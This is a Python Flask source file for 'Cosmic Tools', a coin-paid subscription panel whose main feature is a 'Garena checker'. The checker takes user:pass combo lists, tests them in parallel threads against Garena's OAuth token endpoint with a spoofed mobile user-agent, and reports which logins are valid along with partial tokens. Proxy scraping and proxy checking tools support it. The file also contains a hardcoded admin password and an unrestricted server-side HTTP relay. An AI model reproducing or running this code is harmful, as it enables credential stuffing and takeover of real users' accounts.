#!/usr/bin/env python3
"""
Cosmic Tools All In One — Flask Application Entry Point
"""
from __future__ import annotations

import os
import sqlite3
import hashlib
import secrets
import json
import threading
import time
import re
from datetime import datetime, timedelta
from functools import wraps
from pathlib import Path
from typing import Optional

from flask import (
    Flask, render_template, request, redirect, url_for,
    session, flash, jsonify, g, abort, send_from_directory
)
from werkzeug.security import generate_password_hash, check_password_hash

# ── App config ────────────────────────────────────────────────────────────────
BASE_DIR   = Path(__file__).parent
DB_PATH    = BASE_DIR / "cosmic.db"
UPLOAD_DIR = BASE_DIR / "uploads"
UPLOAD_DIR.mkdir(exist_ok=True)

app = Flask(__name__, template_folder=str(BASE_DIR / "templates"), static_folder=str(BASE_DIR / "static"))
app.secret_key = os.environ.get("SECRET_KEY", secrets.token_hex(32))
app.config["MAX_CONTENT_LENGTH"] = 16 * 1024 * 1024   # 16 MB


# ── Database helpers ──────────────────────────────────────────────────────────
def get_db() -> sqlite3.Connection:
    if "db" not in g:
        g.db = sqlite3.connect(str(DB_PATH), detect_types=sqlite3.PARSE_DECLTYPES)
        g.db.row_factory = sqlite3.Row
        g.db.execute("PRAGMA journal_mode=WAL")
        g.db.execute("PRAGMA foreign_keys=ON")
    return g.db


@app.teardown_appcontext
def close_db(exc=None):
    db = g.pop("db", None)
    if db:
        db.close()


def init_db():
    schema = (BASE_DIR / "schema.sql").read_text()
    with sqlite3.connect(str(DB_PATH)) as con:
        con.executescript(schema)
        pw_hash = generate_password_hash("9941025619")
        con.execute(
            "UPDATE users SET password_hash=? WHERE username='CosmicAdmin'",
            (pw_hash,)
        )
        con.commit()


def query_db(sql: str, args=(), one=False):
    cur = get_db().execute(sql, args)
    rv  = cur.fetchall()
    return (rv[0] if rv else None) if one else rv


def mutate_db(sql: str, args=()):
    db  = get_db()
    cur = db.execute(sql, args)
    db.commit()
    return cur.lastrowid


# ── Auth helpers ──────────────────────────────────────────────────────────────
PLAN_RANK = {"none": 0, "starter": 1, "professional": 2, "vip": 3}


def get_current_user() -> Optional[sqlite3.Row]:
    uid = session.get("user_id")
    if not uid:
        return None
    return query_db("SELECT * FROM users WHERE id=?", (uid,), one=True)


def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get("user_id"):
            return redirect(url_for("login"))
        return f(*args, **kwargs)
    return decorated


def admin_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        user = get_current_user()
        if not user or not user["is_admin"]:
            abort(403)
        return f(*args, **kwargs)
    return decorated


def plan_active(user: sqlite3.Row) -> bool:
    if not user or user["plan"] == "none":
        return False
    if user["plan"] == "vip":
        return True
    exp = user["plan_expires_at"]
    if not exp:
        return False
    try:
        return datetime.fromisoformat(exp) > datetime.utcnow()
    except ValueError:
        return False


def enforce_plan_expiry(user: sqlite3.Row):
    if not user or user["plan"] in ("none", "vip"):
        return
    if not plan_active(user):
        mutate_db(
            "UPDATE users SET plan='none', plan_expires_at=NULL WHERE id=?",
            (user["id"],)
        )


def can_use_tool(user: sqlite3.Row, tool: sqlite3.Row) -> bool:
    if not user or not tool:
        return False
    if not plan_active(user):
        return False
    ur = PLAN_RANK.get(user["plan"], 0)
    tr = PLAN_RANK.get(tool["required_plan"], 1)
    return ur >= tr


def log_activity(user_id, action, detail=""):
    ip = request.remote_addr or "unknown"
    mutate_db(
        "INSERT INTO activity_log(user_id,action,detail,ip_address) VALUES(?,?,?,?)",
        (user_id, action, detail, ip)
    )


# Make can_use available in Jinja2 templates
@app.context_processor
def inject_helpers():
    user = get_current_user()
    return dict(
        current_user=user,
        can_use=lambda tool: can_use_tool(user, tool) if user else False,
        plan_active_flag=plan_active(user) if user else False,
        PLAN_RANK=PLAN_RANK,
    )


# ── Routes: Auth ──────────────────────────────────────────────────────────────
@app.route("/")
def index():
    if session.get("user_id"):
        return redirect(url_for("dashboard"))
    return redirect(url_for("login"))


@app.route("/login", methods=["GET", "POST"])
def login():
    if session.get("user_id"):
        return redirect(url_for("dashboard"))
    error = None
    if request.method == "POST":
        identifier = request.form.get("identifier", "").strip()
        password   = request.form.get("password", "").strip()
        if not identifier or not password:
            error = "All fields required."
        else:
            user = query_db(
                "SELECT * FROM users WHERE (username=? OR email=?) AND is_banned=0",
                (identifier, identifier), one=True
            )
            if user and check_password_hash(user["password_hash"], password):
                session.clear()
                session["user_id"]  = user["id"]
                session.permanent   = True
                enforce_plan_expiry(user)
                mutate_db(
                    "UPDATE users SET last_login=? WHERE id=?",
                    (datetime.utcnow().isoformat(), user["id"])
                )
                log_activity(user["id"], "login")
                return redirect(
                    url_for("admin_panel") if user["is_admin"] else url_for("dashboard")
                )
            else:
                error = "Invalid credentials or account banned."
    return render_template("login.html", error=error)


@app.route("/register", methods=["GET", "POST"])
def register():
    if session.get("user_id"):
        return redirect(url_for("dashboard"))
    error = None
    if request.method == "POST":
        username = request.form.get("username", "").strip()
        email    = request.form.get("email", "").strip()
        password = request.form.get("password", "").strip()
        confirm  = request.form.get("confirm", "").strip()

        if not all([username, email, password, confirm]):
            error = "All fields are required."
        elif password != confirm:
            error = "Passwords do not match."
        elif len(password) < 6:
            error = "Password must be at least 6 characters."
        elif not re.match(r"^[A-Za-z0-9_]{3,24}$", username):
            error = "Username: 3-24 alphanumeric/underscore characters."
        elif not re.match(r"[^@]+@[^@]+\.[^@]+", email):
            error = "Invalid email address."
        else:
            existing = query_db(
                "SELECT id FROM users WHERE username=? OR email=?",
                (username, email), one=True
            )
            if existing:
                error = "Username or email already taken."
            else:
                pw_hash = generate_password_hash(password)
                uid = mutate_db(
                    "INSERT INTO users(username,email,password_hash) VALUES(?,?,?)",
                    (username, email, pw_hash)
                )
                session["user_id"] = uid
                log_activity(uid, "register")
                flash("Welcome to Cosmic Tools! Purchase a plan to unlock tools.", "success")
                return redirect(url_for("dashboard"))
    return render_template("register.html", error=error)


@app.route("/logout")
def logout():
    uid = session.get("user_id")
    if uid:
        log_activity(uid, "logout")
    session.clear()
    return redirect(url_for("login"))


# ── Routes: Dashboard & Tools ─────────────────────────────────────────────────
@app.route("/dashboard")
@login_required
def dashboard():
    user = get_current_user()
    enforce_plan_expiry(user)
    # Reload fresh after potential expiry update
    user = get_current_user()
    tools = query_db("SELECT * FROM tools WHERE is_active=1 ORDER BY sort_order")
    recent_runs = query_db(
        "SELECT tr.*, t.name as tool_name FROM tool_runs tr "
        "LEFT JOIN tools t ON tr.tool_id=t.id "
        "WHERE tr.user_id=? ORDER BY tr.created_at DESC LIMIT 8",
        (user["id"],)
    )
    return render_template("dashboard.html",
        user=user,
        tools=tools,
        recent_runs=recent_runs,
        plan_active=plan_active(user),
    )


@app.route("/tool/<slug>")
@login_required
def tool_page(slug):
    user = get_current_user()
    enforce_plan_expiry(user)
    user = get_current_user()
    tool = query_db("SELECT * FROM tools WHERE slug=? AND is_active=1", (slug,), one=True)
    if not tool:
        abort(404)
    if not can_use_tool(user, tool):
        plans = query_db("SELECT * FROM plans ORDER BY price_coins")
        return render_template("locked.html", user=user, tool=tool,
                               required_plan=tool["required_plan"], plans=plans)
    # Log tool run
    mutate_db(
        "INSERT INTO tool_runs(user_id,tool_id) VALUES(?,?)",
        (user["id"], tool["id"])
    )
    return render_template(f"tools/{slug}.html", user=user, tool=tool)


# ── Routes: Garena Checker API ────────────────────────────────────────────────
@app.route("/api/checker/garena", methods=["POST"])
@login_required
def api_garena_checker():
    user = get_current_user()
    enforce_plan_expiry(user)
    user = get_current_user()
    tool = query_db("SELECT * FROM tools WHERE slug='garena-checker'", one=True)
    if not can_use_tool(user, tool):
        return jsonify({"error": "Plan upgrade required."}), 403

    data       = request.json or {}
    combo_text = data.get("combo", "").strip()
    threads    = min(int(data.get("threads", 5)), 15)
    region     = data.get("region", "")

    if not combo_text:
        return jsonify({"error": "No combo provided."}), 400

    lines = [l.strip() for l in combo_text.splitlines() if ":" in l.strip()][:200]
    if not lines:
        return jsonify({"error": "No valid lines found (format: user:pass)."}), 400

    job_id = mutate_db(
        "INSERT INTO checker_jobs(user_id,total_lines,status) VALUES(?,?,'queued')",
        (user["id"], len(lines))
    )
    log_activity(user["id"], "checker_start", f"job={job_id} lines={len(lines)}")

    t = threading.Thread(
        target=_run_garena_checker,
        args=(job_id, lines, threads, region, user["id"]),
        daemon=True
    )
    t.start()
    return jsonify({"job_id": job_id, "total": len(lines), "status": "queued"})


def _run_garena_checker(job_id: int, lines: list, threads: int, region: str, user_id: int):
    """Background Garena checker — adapted from REICHECKER logic."""
    import requests as req
    from concurrent.futures import ThreadPoolExecutor, as_completed

    results = []
    valid = invalid = clean = 0

    with sqlite3.connect(str(DB_PATH)) as con:
        con.execute("UPDATE checker_jobs SET status='running' WHERE id=?", (job_id,))
        con.commit()

    GARENA_OAUTH = "https://oauth2.garena.com/oauth2/token"
    CLIENT_ID    = "10100"
    MSDK_UA = (
        "Mozilla/5.0 (Linux; Android 15; Lenovo TB-9707F Build/AP3A.240905.015.A2; wv) "
        "AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/144.0.7559.59 "
        "Mobile Safari/537.36; GarenaMSDK/5.12.1(Lenovo TB-9707F ;Android 15;en;us;)"
    )

    def check_account(line: str) -> dict:
        parts = line.split(":", 1)
        if len(parts) != 2:
            return {"line": line, "status": "invalid", "reason": "bad format"}
        account, password = parts[0].strip(), parts[1].strip()
        headers = {
            "User-Agent":   MSDK_UA,
            "Content-Type": "application/x-www-form-urlencoded",
        }
        payload = {
            "grant_type":    "password",
            "client_id":     CLIENT_ID,
            "username":      account,
            "password":      password,
            "response_type": "token",
        }
        try:
            r = req.post(GARENA_OAUTH, data=payload, headers=headers, timeout=12)
            if r.status_code == 200:
                rj    = r.json()
                token = rj.get("access_token", "")
                uid   = rj.get("open_id", "")
                return {
                    "line":    line,
                    "status":  "valid",
                    "account": account,
                    "uid":     uid,
                    "token":   token[:20] + "...",
                    "clean":   True,
                }
            return {"line": line, "status": "invalid", "reason": f"HTTP {r.status_code}"}
        except Exception as e:
            return {"line": line, "status": "error", "reason": str(e)[:60]}

    done = 0
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futures = {pool.submit(check_account, l): l for l in lines}
        for fut in as_completed(futures):
            res = fut.result()
            results.append(res)
            done += 1
            if res["status"] == "valid":
                valid += 1
                if res.get("clean"):
                    clean += 1
            else:
                invalid += 1
            with sqlite3.connect(str(DB_PATH)) as con:
                con.execute(
                    "UPDATE checker_jobs SET processed=?,valid_count=?,invalid_count=?,clean_count=? WHERE id=?",
                    (done, valid, invalid, clean, job_id)
                )
                con.commit()

    result_json = json.dumps({
        "results": results,
        "summary": {"total": len(lines), "valid": valid, "invalid": invalid, "clean": clean}
    })
    with sqlite3.connect(str(DB_PATH)) as con:
        con.execute(
            "UPDATE checker_jobs SET status='done', result_json=?, finished_at=? WHERE id=?",
            (result_json, datetime.utcnow().isoformat(), job_id)
        )
        con.commit()


@app.route("/api/checker/job/<int:job_id>", methods=["GET"])
@login_required
def api_checker_job(job_id):
    user = get_current_user()
    job  = query_db(
        "SELECT * FROM checker_jobs WHERE id=? AND user_id=?",
        (job_id, user["id"]), one=True
    )
    if not job:
        return jsonify({"error": "Not found"}), 404
    d = dict(job)
    if d.get("result_json"):
        d["results"] = json.loads(d["result_json"])
        del d["result_json"]
    return jsonify(d)


# ── Routes: Proxy Checker API ─────────────────────────────────────────────────
@app.route("/api/proxy/check", methods=["POST"])
@login_required
def api_proxy_check():
    user = get_current_user()
    enforce_plan_expiry(user)
    user = get_current_user()
    tool = query_db("SELECT * FROM tools WHERE slug='proxy-checker'", one=True)
    if not can_use_tool(user, tool):
        return jsonify({"error": "Plan upgrade required."}), 403

    data       = request.json or {}
    proxy_list = data.get("proxies", "").strip()
    proto      = data.get("protocol", "http")
    test_url   = data.get("test_url", "https://httpbin.org/ip").strip() or "https://httpbin.org/ip"

    proxies = [p.strip() for p in proxy_list.splitlines() if p.strip()][:500]
    if not proxies:
        return jsonify({"error": "No proxies provided."}), 400

    job_id = mutate_db(
        "INSERT INTO proxy_checks(user_id,total,status) VALUES(?,?,'queued')",
        (user["id"], len(proxies))
    )
    t = threading.Thread(
        target=_run_proxy_checker,
        args=(job_id, proxies, proto, test_url, user["id"]),
        daemon=True
    )
    t.start()
    return jsonify({"job_id": job_id, "total": len(proxies), "status": "queued"})


def _run_proxy_checker(job_id: int, proxies: list, proto: str, test_url: str, user_id: int):
    import requests as req
    from concurrent.futures import ThreadPoolExecutor, as_completed

    results = []
    alive = dead = 0

    with sqlite3.connect(str(DB_PATH)) as con:
        con.execute("UPDATE proxy_checks SET status='running' WHERE id=?", (job_id,))
        con.commit()

    def check_proxy(proxy: str) -> dict:
        ptype     = proto.lower()
        proxy_url = f"{ptype}://{proxy}" if "://" not in proxy else proxy
        try:
            start = time.time()
            r = req.get(
                test_url,
                proxies={"http": proxy_url, "https": proxy_url},
                timeout=8
            )
            ms = int((time.time() - start) * 1000)
            if r.status_code == 200:
                try:
                    ip = r.json().get("origin", "?")
                except Exception:
                    ip = "?"
                return {"proxy": proxy, "status": "alive", "ms": ms, "ip": ip}
            return {"proxy": proxy, "status": "dead", "reason": f"HTTP {r.status_code}"}
        except Exception as e:
            return {"proxy": proxy, "status": "dead", "reason": str(e)[:60]}

    done = 0
    with ThreadPoolExecutor(max_workers=20) as pool:
        futures = {pool.submit(check_proxy, p): p for p in proxies}
        for fut in as_completed(futures):
            res = fut.result()
            results.append(res)
            done += 1
            if res["status"] == "alive":
                alive += 1
            else:
                dead += 1
            with sqlite3.connect(str(DB_PATH)) as con:
                con.execute(
                    "UPDATE proxy_checks SET alive=?,dead=?,processed=? WHERE id=?",
                    (alive, dead, done, job_id)
                )
                con.commit()

    result_json = json.dumps({"results": results})
    with sqlite3.connect(str(DB_PATH)) as con:
        con.execute(
            "UPDATE proxy_checks SET status='done', result_json=?, finished_at=? WHERE id=?",
            (result_json, datetime.utcnow().isoformat(), job_id)
        )
        con.commit()


@app.route("/api/proxy/job/<int:job_id>", methods=["GET"])
@login_required
def api_proxy_job(job_id):
    user = get_current_user()
    job  = query_db(
        "SELECT * FROM proxy_checks WHERE id=? AND user_id=?",
        (job_id, user["id"]), one=True
    )
    if not job:
        return jsonify({"error": "Not found"}), 404
    d = dict(job)
    if d.get("result_json"):
        d["results"] = json.loads(d["result_json"])
        del d["result_json"]
    return jsonify(d)


# ── Routes: Proxy Scraper API ─────────────────────────────────────────────────
@app.route("/api/proxy/scrape", methods=["POST"])
@login_required
def api_proxy_scrape():
    user = get_current_user()
    enforce_plan_expiry(user)
    user = get_current_user()
    tool = query_db("SELECT * FROM tools WHERE slug='proxy-scraper'", one=True)
    if not can_use_tool(user, tool):
        return jsonify({"error": "Plan upgrade required."}), 403

    data     = request.json or {}
    protocol = data.get("protocol", "http").lower()
    country  = data.get("country", "").upper()

    # Public free proxy sources
    import requests as req
    scraped = []

    sources = {
        "http":   "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "socks4": "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
        "socks5": "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    }
    url = sources.get(protocol, sources["http"])
    try:
        r = req.get(url, timeout=15)
        if r.status_code == 200:
            lines = [l.strip() for l in r.text.splitlines() if re.match(r'^\d+\.\d+\.\d+\.\d+:\d+$', l.strip())]
            scraped = lines[:1000]
    except Exception as e:
        return jsonify({"error": f"Scrape failed: {str(e)[:80]}"}), 500

    log_activity(user["id"], "proxy_scrape", f"proto={protocol} count={len(scraped)}")
    return jsonify({"proxies": scraped, "count": len(scraped), "protocol": protocol})


# ── Routes: API Request Proxy ─────────────────────────────────────────────────
@app.route("/api/request-proxy", methods=["POST"])
@login_required
def api_request_proxy():
    """Server-side HTTP relay for the API Tester tool."""
    user = get_current_user()
    enforce_plan_expiry(user)
    user = get_current_user()
    tool = query_db("SELECT * FROM tools WHERE slug='api-tester'", one=True)
    if not can_use_tool(user, tool):
        return jsonify({"error": "Plan upgrade required."}), 403

    import requests as req
    data    = request.json or {}
    method  = data.get("method", "GET").upper()
    url     = data.get("url", "").strip()
    headers = data.get("headers", {}) or {}
    body    = data.get("body", None)

    if not url or not url.startswith(("http://", "https://")):
        return jsonify({"error": "Invalid or missing URL."}), 400

    # Strip hop-by-hop headers
    forbidden = {"host", "content-length", "transfer-encoding", "connection"}
    headers   = {k: v for k, v in headers.items() if k.lower() not in forbidden}

    try:
        start = time.time()
        resp  = req.request(
            method, url,
            headers=headers,
            data=body.encode() if body else None,
            timeout=20,
            allow_redirects=True,
            verify=True,
        )
        ms = int((time.time() - start) * 1000)
        try:
            body_text = resp.text
        except Exception:
            body_text = "(binary response)"
        return jsonify({
            "status":           resp.status_code,
            "ms":               ms,
            "body":             body_text[:50000],
            "response_headers": dict(resp.headers),
        })
    except req.exceptions.SSLError:
        return jsonify({"error": "SSL certificate error for target URL."}), 502
    except req.exceptions.ConnectionError:
        return jsonify({"error": "Connection refused or DNS lookup failed."}), 502
    except req.exceptions.Timeout:
        return jsonify({"error": "Request timed out (20s)."}), 504
    except Exception as e:
        return jsonify({"error": str(e)[:120]}), 500


# ── Routes: Coins & Plans ─────────────────────────────────────────────────────
@app.route("/coins")
@login_required
def coins_page():
    user     = get_current_user()
    packages = query_db("SELECT * FROM coin_packages WHERE is_active=1 ORDER BY coins")
    my_requests = query_db(
        "SELECT pr.*, cp.name as package_name, cp.coins as pkg_coins "
        "FROM payment_requests pr "
        "LEFT JOIN coin_packages cp ON pr.package_id=cp.id "
        "WHERE pr.user_id=? ORDER BY pr.created_at DESC LIMIT 20",
        (user["id"],)
    )
    return render_template("coins.html", user=user, packages=packages,
                           my_requests=my_requests)


@app.route("/coins/request", methods=["POST"])
@login_required
def coins_request():
    user     = get_current_user()
    pkg_id   = request.form.get("package_id", type=int)
    ref_code = request.form.get("reference_code", "").strip()
    notes    = request.form.get("notes", "").strip()

    pkg = query_db(
        "SELECT * FROM coin_packages WHERE id=? AND is_active=1",
        (pkg_id,), one=True
    )
    if not pkg:
        flash("Invalid package selected.", "error")
        return redirect(url_for("coins_page"))
    if not ref_code:
        flash("Reference code is required.", "error")
        return redirect(url_for("coins_page"))

    mutate_db(
        "INSERT INTO payment_requests(user_id,package_id,coins_requested,amount_php,reference_code,notes) "
        "VALUES(?,?,?,?,?,?)",
        (user["id"], pkg["id"], pkg["coins"], pkg["price_php"], ref_code, notes)
    )
    log_activity(user["id"], "coin_request", f"pkg={pkg['name']} ref={ref_code}")
    flash("Payment request submitted! Admin will review and credit your coins shortly.", "success")
    return redirect(url_for("coins_page"))


@app.route("/plans")
@login_required
def plans_page():
    user  = get_current_user()
    enforce_plan_expiry(user)
    user  = get_current_user()
    plans = query_db("SELECT * FROM plans ORDER BY price_coins")
    return render_template("plans.html", user=user, plans=plans,
                           plan_active=plan_active(user))


@app.route("/plans/buy", methods=["POST"])
@login_required
def buy_plan():
    user = get_current_user()
    enforce_plan_expiry(user)
    slug = request.form.get("plan_slug", "").strip()
    plan = query_db("SELECT * FROM plans WHERE slug=?", (slug,), one=True)
    if not plan:
        flash("Plan not found.", "error")
        return redirect(url_for("plans_page"))

    user = get_current_user()
    if user["coins"] < plan["price_coins"]:
        flash(f"Insufficient coins. You need ◈{plan['price_coins']} coins.", "error")
        return redirect(url_for("plans_page"))

    exp = None
    if plan["duration_days"]:
        exp = (datetime.utcnow() + timedelta(days=plan["duration_days"])).isoformat()

    mutate_db(
        "UPDATE users SET coins=coins-?, plan=?, plan_expires_at=? WHERE id=?",
        (plan["price_coins"], plan["slug"], exp, user["id"])
    )
    log_activity(user["id"], "buy_plan", f"plan={slug}")
    flash(f"🎉 {plan['name']} activated successfully!", "success")
    return redirect(url_for("dashboard"))


# ── Routes: Profile ───────────────────────────────────────────────────────────
@app.route("/profile")
@login_required
def profile():
    user = get_current_user()
    enforce_plan_expiry(user)
    user = get_current_user()
    activity = query_db(
        "SELECT * FROM activity_log WHERE user_id=? ORDER BY created_at DESC LIMIT 30",
        (user["id"],)
    )
    return render_template("profile.html", user=user, activity=activity,
                           plan_active=plan_active(user))


@app.route("/profile/change-password", methods=["POST"])
@login_required
def change_password():
    user        = get_current_user()
    current_pw  = request.form.get("current_password", "").strip()
    new_pw      = request.form.get("new_password", "").strip()
    confirm_pw  = request.form.get("confirm_password", "").strip()

    if not all([current_pw, new_pw, confirm_pw]):
        flash("All password fields are required.", "error")
        return redirect(url_for("profile"))
    if not check_password_hash(user["password_hash"], current_pw):
        flash("Current password is incorrect.", "error")
        return redirect(url_for("profile"))
    if new_pw != confirm_pw:
        flash("New passwords do not match.", "error")
        return redirect(url_for("profile"))
    if len(new_pw) < 6:
        flash("Password must be at least 6 characters.", "error")
        return redirect(url_for("profile"))

    mutate_db(
        "UPDATE users SET password_hash=? WHERE id=?",
        (generate_password_hash(new_pw), user["id"])
    )
    log_activity(user["id"], "change_password")
    flash("Password updated successfully.", "success")
    return redirect(url_for("profile"))


# ── Routes: Admin Panel ───────────────────────────────────────────────────────
@app.route("/admin")
@login_required
@admin_required
def admin_panel():
    user = get_current_user()

    total_users    = query_db("SELECT COUNT(*) as c FROM users WHERE is_admin=0", one=True)["c"]
    pending_payments = query_db(
        "SELECT COUNT(*) as c FROM payment_requests WHERE status='pending'", one=True
    )["c"]
    active_plans   = query_db(
        "SELECT COUNT(*) as c FROM users WHERE plan!='none' AND is_admin=0", one=True
    )["c"]
    total_jobs     = query_db("SELECT COUNT(*) as c FROM checker_jobs", one=True)["c"]
    recent_users   = query_db(
        "SELECT * FROM users WHERE is_admin=0 ORDER BY created_at DESC LIMIT 10"
    )

    stats = {
        "total_users":      total_users,
        "pending_payments": pending_payments,
        "active_plans":     active_plans,
        "total_jobs":       total_jobs,
    }
    return render_template("admin/panel.html",
        user=user, stats=stats, recent_users=recent_users
    )


@app.route("/admin/users")
@login_required
@admin_required
def admin_users():
    user  = get_current_user()
    users = query_db("SELECT * FROM users ORDER BY created_at DESC")
    return render_template("admin/users.html", user=user, users=users)


@app.route("/admin/user/<int:uid>")
@login_required
@admin_required
def admin_view_user(uid):
    user   = get_current_user()
    target = query_db("SELECT * FROM users WHERE id=?", (uid,), one=True)
    if not target:
        abort(404)
    plans = query_db("SELECT * FROM plans ORDER BY price_coins")
    return render_template("admin/edit_user.html", user=user, target=target, plans=plans)


@app.route("/admin/user/<int:uid>/edit", methods=["GET", "POST"])
@login_required
@admin_required
def admin_edit_user(uid):
    user   = get_current_user()
    target = query_db("SELECT * FROM users WHERE id=?", (uid,), one=True)
    if not target:
        abort(404)
    plans = query_db("SELECT * FROM plans ORDER BY price_coins")

    if request.method == "GET":
        return render_template("admin/edit_user.html", user=user, target=target, plans=plans)

    # POST: apply edits
    new_plan    = request.form.get("plan", target["plan"])
    new_coins   = request.form.get("coins", type=int, default=target["coins"])
    new_expiry  = request.form.get("plan_expires_at", "").strip() or None
    new_pw      = request.form.get("new_password", "").strip()

    # Auto-compute expiry if admin set plan without custom date
    if new_expiry is None and new_plan not in ("none", "vip"):
        plan_obj = query_db("SELECT * FROM plans WHERE slug=?", (new_plan,), one=True)
        if plan_obj and plan_obj["duration_days"]:
            new_expiry = (datetime.utcnow() + timedelta(days=plan_obj["duration_days"])).isoformat()
    if new_plan == "vip":
        new_expiry = None

    mutate_db(
        "UPDATE users SET plan=?, plan_expires_at=?, coins=? WHERE id=?",
        (new_plan, new_expiry, new_coins, uid)
    )
    if new_pw and len(new_pw) >= 6:
        mutate_db(
            "UPDATE users SET password_hash=? WHERE id=?",
            (generate_password_hash(new_pw), uid)
        )

    log_activity(user["id"], "admin_edit_user", f"uid={uid} plan={new_plan}")
    flash(f"User @{target['username']} updated.", "success")
    return redirect(url_for("admin_users"))


@app.route("/admin/user/<int:uid>/ban", methods=["POST"])
@login_required
@admin_required
def admin_toggle_ban(uid):
    admin  = get_current_user()
    target = query_db("SELECT * FROM users WHERE id=?", (uid,), one=True)
    if not target or target["is_admin"]:
        flash("Cannot ban this user.", "error")
        return redirect(url_for("admin_users"))

    new_state = 0 if target["is_banned"] else 1
    mutate_db("UPDATE users SET is_banned=? WHERE id=?", (new_state, uid))
    action = "banned" if new_state else "unbanned"
    log_activity(admin["id"], f"admin_{action}", f"uid={uid}")
    flash(f"User @{target['username']} {action}.", "success" if not new_state else "info")
    return redirect(url_for("admin_users"))


@app.route("/admin/payments")
@login_required
@admin_required
def admin_payments():
    user = get_current_user()
    reqs = query_db(
        "SELECT pr.*, u.username, cp.name as package_name "
        "FROM payment_requests pr "
        "JOIN users u ON pr.user_id=u.id "
        "LEFT JOIN coin_packages cp ON pr.package_id=cp.id "
        "ORDER BY CASE pr.status WHEN 'pending' THEN 0 ELSE 1 END, pr.created_at DESC"
    )
    return render_template("admin/payments.html", user=user, requests=reqs)


@app.route("/admin/payment/<int:req_id>/approve", methods=["POST"])
@login_required
@admin_required
def admin_approve_payment(req_id):
    admin = get_current_user()
    pr    = query_db("SELECT * FROM payment_requests WHERE id=?", (req_id,), one=True)
    if not pr or pr["status"] != "pending":
        flash("Request not found or already processed.", "error")
        return redirect(url_for("admin_payments"))

    mutate_db(
        "UPDATE payment_requests SET status='approved', reviewed_at=?, reviewed_by=? WHERE id=?",
        (datetime.utcnow().isoformat(), admin["id"], req_id)
    )
    mutate_db(
        "UPDATE users SET coins=coins+? WHERE id=?",
        (pr["coins_requested"], pr["user_id"])
    )
    log_activity(admin["id"], "approve_payment", f"req={req_id} +{pr['coins_requested']} coins")
    flash(f"Approved — ◈{pr['coins_requested']} coins added to user.", "success")
    return redirect(url_for("admin_payments"))


@app.route("/admin/payment/<int:req_id>/reject", methods=["POST"])
@login_required
@admin_required
def admin_reject_payment(req_id):
    admin = get_current_user()
    note  = request.form.get("note", "").strip()
    pr    = query_db("SELECT * FROM payment_requests WHERE id=?", (req_id,), one=True)
    if not pr or pr["status"] != "pending":
        flash("Request not found or already processed.", "error")
        return redirect(url_for("admin_payments"))

    mutate_db(
        "UPDATE payment_requests SET status='rejected', admin_note=?, reviewed_at=?, reviewed_by=? WHERE id=?",
        (note, datetime.utcnow().isoformat(), admin["id"], req_id)
    )
    log_activity(admin["id"], "reject_payment", f"req={req_id}")
    flash("Payment request rejected.", "info")
    return redirect(url_for("admin_payments"))


# ── Error handlers ────────────────────────────────────────────────────────────
@app.errorhandler(403)
def forbidden(e):
    return render_template("login.html", error="Access denied."), 403


@app.errorhandler(404)
def not_found(e):
    user = get_current_user()
    return render_template("404.html", user=user), 404


@app.route("/favicon.ico")
def favicon():
    return send_from_directory(str(BASE_DIR / "static"), "favicon.ico",
                               mimetype="image/vnd.microsoft.icon") if \
           (BASE_DIR / "static" / "favicon.ico").exists() else ("", 204)


# ── Entry point ───────────────────────────────────────────────────────────────
if __name__ == "__main__":
    init_db()
    port = int(os.environ.get("PORT", 5000))
    print(f"✦ Cosmic Tools V15 — starting on http://0.0.0.0:{port}")
    app.run(debug=False, host="0.0.0.0", port=port)
